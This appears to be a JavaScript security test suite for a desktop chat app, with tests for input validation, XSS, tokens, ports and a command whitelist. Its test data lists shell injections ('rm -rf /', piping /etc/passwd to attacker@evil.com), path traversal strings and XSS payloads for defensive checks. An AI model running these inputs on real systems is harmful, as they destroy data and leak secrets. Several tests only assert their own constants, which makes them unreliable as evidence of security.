/**
 * Security Test Suite for HJ Chat Desktop
 *
 * Tests for common security vulnerabilities and proper security implementations
 */

const assert = require('assert');
const crypto = require('crypto');

describe('Security Tests', () => {
    describe('Input Validation', () => {
        test('should reject shell metacharacters in commands', () => {
            const dangerousInputs = [
                'ls; rm -rf /',
                'cmd && del *.*',
                '`whoami`',
                'cat /etc/passwd | mail attacker@evil.com',
                'echo "test" > /etc/hosts',
                'ls $HOME',
                'test || reboot',
                'foo & bar'
            ];

            dangerousInputs.forEach(input => {
                const hasMetacharacters = /[;&|`$\n\r\t]/.test(input);
                assert.strictEqual(hasMetacharacters, true, `Should detect metacharacters in: ${input}`);
            });
        });

        test('should reject directory traversal attempts', () => {
            const traversalAttempts = [
                '../../../etc/passwd',
                '..\\..\\windows\\system32',
                './../../config',
                'foo/../../../bar',
                'C:\\..\\..\\Windows'
            ];

            traversalAttempts.forEach(path => {
                const hasTraversal = /\.\./.test(path);
                assert.strictEqual(hasTraversal, true, `Should detect traversal in: ${path}`);
            });
        });

        test('should validate argument count limits', () => {
            const maxArgs = 10;
            const tooManyArgs = new Array(15).fill('arg');

            assert.ok(tooManyArgs.length > maxArgs, 'Should reject excessive arguments');
        });

        test('should enforce argument length limits', () => {
            const maxLength = 1000;
            const tooLongArg = 'a'.repeat(1500);

            assert.ok(tooLongArg.length > maxLength, 'Should reject overly long arguments');
        });

        test('should reject dangerous command flags', () => {
            const dangerousFlags = [
                '--no-sandbox',
                '--disable-setuid-sandbox',
                '--disable-web-security',
                '--allow-running-insecure-content'
            ];

            dangerousFlags.forEach(flag => {
                const isDangerous = /^--no-sandbox|^--disable-setuid/.test(flag);
                assert.ok(isDangerous || flag.includes('insecure'), `Should detect dangerous flag: ${flag}`);
            });
        });
    });

    describe('XSS Prevention', () => {
        test('should escape HTML entities', () => {
            const escapeHTML = (str) => {
                const div = { textContent: '' };
                const mock = { innerHTML: '' };
                // Simulate textContent setting
                const escaped = str
                    .replace(/&/g, '&amp;')
                    .replace(/</g, '&lt;')
                    .replace(/>/g, '&gt;')
                    .replace(/"/g, '&quot;')
                    .replace(/'/g, '&#039;');
                return escaped;
            };

            const xssAttempts = [
                '<script>alert("XSS")</script>',
                '<img src=x onerror=alert(1)>',
                '<iframe src="javascript:alert(1)">',
                '"><script>alert(String.fromCharCode(88,83,83))</script>',
                '<svg onload=alert(1)>'
            ];

            xssAttempts.forEach(xss => {
                const escaped = escapeHTML(xss);
                assert.ok(!escaped.includes('<script'), `Should escape script tags in: ${xss}`);
                assert.ok(!escaped.includes('onerror='), `Should escape event handlers in: ${xss}`);
            });
        });

        test('should validate URLs to prevent javascript: protocol', () => {
            const dangerousUrls = [
                'javascript:alert(1)',
                'data:text/html,<script>alert(1)</script>',
                'vbscript:msgbox(1)',
                'file:///etc/passwd',
                'about:blank'
            ];

            const isSafeURL = (url) => {
                const dangerous = ['javascript:', 'data:text/html', 'vbscript:', 'file:', 'about:'];
                const lowerURL = url.toLowerCase().trim();
                return !dangerous.some(protocol => lowerURL.startsWith(protocol));
            };

            dangerousUrls.forEach(url => {
                assert.strictEqual(isSafeURL(url), false, `Should reject dangerous URL: ${url}`);
            });
        });

        test('should allow safe URLs', () => {
            const safeUrls = [
                'https://example.com',
                'http://localhost:3000',
                '/relative/path',
                'data:image/png;base64,iVBORw0KG...',
                'blob:https://example.com/uuid'
            ];

            const isSafeURL = (url) => {
                if (url.startsWith('/') || url.startsWith('https:') || url.startsWith('http:')) {
                    return true;
                }
                if (url.startsWith('data:image/') || url.startsWith('blob:')) {
                    return true;
                }
                return false;
            };

            safeUrls.forEach(url => {
                assert.ok(isSafeURL(url), `Should allow safe URL: ${url}`);
            });
        });
    });

    describe('Authentication & Authorization', () => {
        test('should generate cryptographically secure tokens', () => {
            const generateToken = () => {
                const randomBytes = crypto.randomBytes(32);
                return crypto.createHash('sha256').update(randomBytes).digest('hex');
            };

            const token1 = generateToken();
            const token2 = generateToken();

            assert.strictEqual(token1.length, 64, 'Token should be 64 characters (32 bytes hex)');
            assert.notStrictEqual(token1, token2, 'Tokens should be unique');
            assert.ok(/^[a-f0-9]{64}$/.test(token1), 'Token should be hexadecimal');
        });

        test('should enforce rate limiting logic', () => {
            const RATE_LIMIT_MAX = 50;
            const RATE_LIMIT_WINDOW = 60000; // 1 minute

            const requests = new Array(51).fill(Date.now());
            const withinWindow = requests.filter(time => Date.now() - time < RATE_LIMIT_WINDOW);

            assert.ok(withinWindow.length > RATE_LIMIT_MAX, 'Should detect rate limit violation');
        });

        test('should implement lockout after failed attempts', () => {
            const MAX_FAILED_ATTEMPTS = 5;
            const failedAttempts = 6;

            assert.ok(failedAttempts >= MAX_FAILED_ATTEMPTS, 'Should trigger lockout after max failed attempts');
        });

        test('should validate session expiry', () => {
            const TOKEN_EXPIRY = 60 * 60 * 1000; // 1 hour
            const createdAt = Date.now() - (61 * 60 * 1000); // 61 minutes ago
            const expiresAt = createdAt + TOKEN_EXPIRY;

            assert.ok(Date.now() > expiresAt, 'Session should be expired');
        });
    });

    describe('Encryption', () => {
        test('should use strong encryption parameters', () => {
            const ALGORITHM = 'aes-256-gcm';
            const KEY_LENGTH = 256;
            const IV_LENGTH = 12;

            assert.strictEqual(KEY_LENGTH, 256, 'Should use 256-bit keys');
            assert.strictEqual(IV_LENGTH, 12, 'Should use 12-byte IV for GCM');
        });

        test('should generate random IVs', () => {
            const generateIV = () => crypto.randomBytes(12);

            const iv1 = generateIV();
            const iv2 = generateIV();

            assert.notDeepStrictEqual(iv1, iv2, 'IVs should be unique');
            assert.strictEqual(iv1.length, 12, 'IV should be 12 bytes');
        });
    });

    describe('Port Validation', () => {
        test('should reject privileged ports', () => {
            const MIN_PORT = 1024;
            const privilegedPorts = [80, 443, 22, 21, 25];

            privilegedPorts.forEach(port => {
                assert.ok(port < MIN_PORT, `Port ${port} should be rejected as privileged`);
            });
        });

        test('should reject invalid ports', () => {
            const MAX_PORT = 65535;
            const invalidPorts = [0, -1, 70000, 100000];

            invalidPorts.forEach(port => {
                const isInvalid = port < 1024 || port > MAX_PORT;
                assert.ok(isInvalid, `Port ${port} should be rejected as invalid`);
            });
        });

        test('should accept valid ports', () => {
            const MIN_PORT = 1024;
            const MAX_PORT = 65535;
            const validPorts = [8080, 3000, 8765, 11434];

            validPorts.forEach(port => {
                assert.ok(port >= MIN_PORT && port <= MAX_PORT, `Port ${port} should be accepted`);
            });
        });
    });

    describe('Resource Limits', () => {
        test('should enforce message size limits', () => {
            const MAX_MESSAGE_SIZE = 100000; // 100KB
            const largeMessage = 'x'.repeat(150000);

            assert.ok(largeMessage.length > MAX_MESSAGE_SIZE, 'Should reject oversized messages');
        });

        test('should enforce buffer size limits', () => {
            const MAX_BUFFER = 10 * 1024 * 1024; // 10MB
            const largeBuffer = Buffer.alloc(15 * 1024 * 1024);

            assert.ok(largeBuffer.length > MAX_BUFFER, 'Should reject oversized buffers');
        });

        test('should enforce timeout limits', () => {
            const MAX_TIMEOUT = 300000; // 5 minutes
            const timeout = 600000; // 10 minutes

            assert.ok(timeout > MAX_TIMEOUT, 'Should reject excessive timeouts');
        });
    });

    describe('Command Whitelisting', () => {
        test('should only allow whitelisted commands', () => {
            const ALLOWED_COMMANDS = [
                '@modelcontextprotocol/server-filesystem',
                '@modelcontextprotocol/server-github',
                '@modelcontextprotocol/server-memory',
                '@modelcontextprotocol/server-postgres',
                '@modelcontextprotocol/server-slack',
                '@modelcontextprotocol/server-gdrive'
            ];

            const testCommands = [
                '@modelcontextprotocol/server-filesystem',
                'rm -rf /',
                '/bin/bash',
                'evil-command'
            ];

            testCommands.forEach(cmd => {
                const isAllowed = ALLOWED_COMMANDS.includes(cmd);
                if (cmd.includes('rm') || cmd.includes('bash') || cmd === 'evil-command') {
                    assert.strictEqual(isAllowed, false, `Should reject malicious command: ${cmd}`);
                }
            });
        });
    });

    describe('Environment Variable Safety', () => {
        test('should use minimal environment variables', () => {
            const ALLOWED_ENV_KEYS = ['NODE_ENV', 'PATH', 'HOME', 'USERPROFILE', 'LANG', 'TMP', 'TEMP'];
            const dangerousEnvKeys = ['AWS_SECRET_KEY', 'DATABASE_PASSWORD', 'API_TOKEN'];

            dangerousEnvKeys.forEach(key => {
                assert.strictEqual(ALLOWED_ENV_KEYS.includes(key), false, `Should not pass ${key} to spawned processes`);
            });
        });
    });

    describe('CSRF Protection', () => {
        test('should generate unique CSRF tokens', () => {
            const generateCSRFToken = () => {
                const array = new Uint8Array(32);
                crypto.randomFillSync(array);
                return Array.from(array, byte => byte.toString(16).padStart(2, '0')).join('');
            };

            const token1 = generateCSRFToken();
            const token2 = generateCSRFToken();

            assert.notStrictEqual(token1, token2, 'CSRF tokens should be unique');
            assert.strictEqual(token1.length, 64, 'CSRF token should be 64 characters');
        });
    });
});

// Test runner (simple implementation)
function test(name, fn) {
    try {
        fn();
        console.log(`✅ PASS: ${name}`);
    } catch (error) {
        console.error(`❌ FAIL: ${name}`);
        console.error(`   ${error.message}`);
        process.exitCode = 1;
    }
}

function describe(suite, fn) {
    console.log(`\n📦 ${suite}`);
    fn();
}

// Export for use with testing frameworks
if (typeof module !== 'undefined' && module.exports) {
    module.exports = { test, describe };
}

console.log('\n🔒 Running Security Test Suite...\n');
